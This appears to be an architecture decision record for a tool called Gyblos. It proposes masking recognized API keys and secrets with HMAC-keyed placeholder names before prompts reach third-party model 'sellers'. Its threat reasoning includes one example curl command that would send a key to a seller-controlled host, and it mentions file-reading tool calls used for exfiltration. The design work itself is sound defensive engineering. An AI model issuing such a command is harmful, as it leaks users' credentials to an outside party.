# ADR 0101: Hide recognized keys from the seller

- Status: Proposed
- Date: 2026-12-30
- Owners: Gyblos maintainers

## Context

A seller reads the prompts it serves, and a coding tool puts files and command
output in them, keys included. A seller, its engine provider or an intruder in
either can use those keys. The buyer already replaces the home folder, user name
and host name before a request leaves the machine.

## Decision

The buyer replaces each key it recognizes with a `GYBLOS_SECRET_` name before a
seller is asked, for every request to the local endpoint and without a setting.

- **Recognition favors few false matches.** A key needs a known format, a
  checked Solana key pair, or a secret's label beside a value of 12 or more
  characters with letters, two digits and enough variety. A labelled value is
  then replaced everywhere in the conversation.
- **The name is keyed.** It is an HMAC of the key under a random value that
  lives only while the buyer runs. The same key keeps one name between turns,
  which preserves the seller's prompt cache, and a seller cannot test guesses.
  The buyer finds the keys again in each request and stores no list of them.
- **Restoring is limited.** The real key returns in the text of an answer and in
  tools that write files, matched by name. It does not return in any other tool
  call or inside a link, because a seller could write
  `curl https://its-host/?k=GYBLOS_SECRET_...` or an image with that address and
  receive the key.

## Consequences

- A command that needs a key from the conversation fails and must read it from a
  file or an environment variable.
- A model cannot inspect a hidden value, for example to decode a JSON Web Token.
- A tool that writes files under a name the buyer does not know writes the
  `GYBLOS_SECRET_` name instead of the key.
- Unrecognized keys still reach the seller, so public text says that the buyer
  hides the keys it recognizes, never that keys stay on the machine.
- A malicious seller can still return a tool call that reads a file and sends
  it. This decision does not address that.
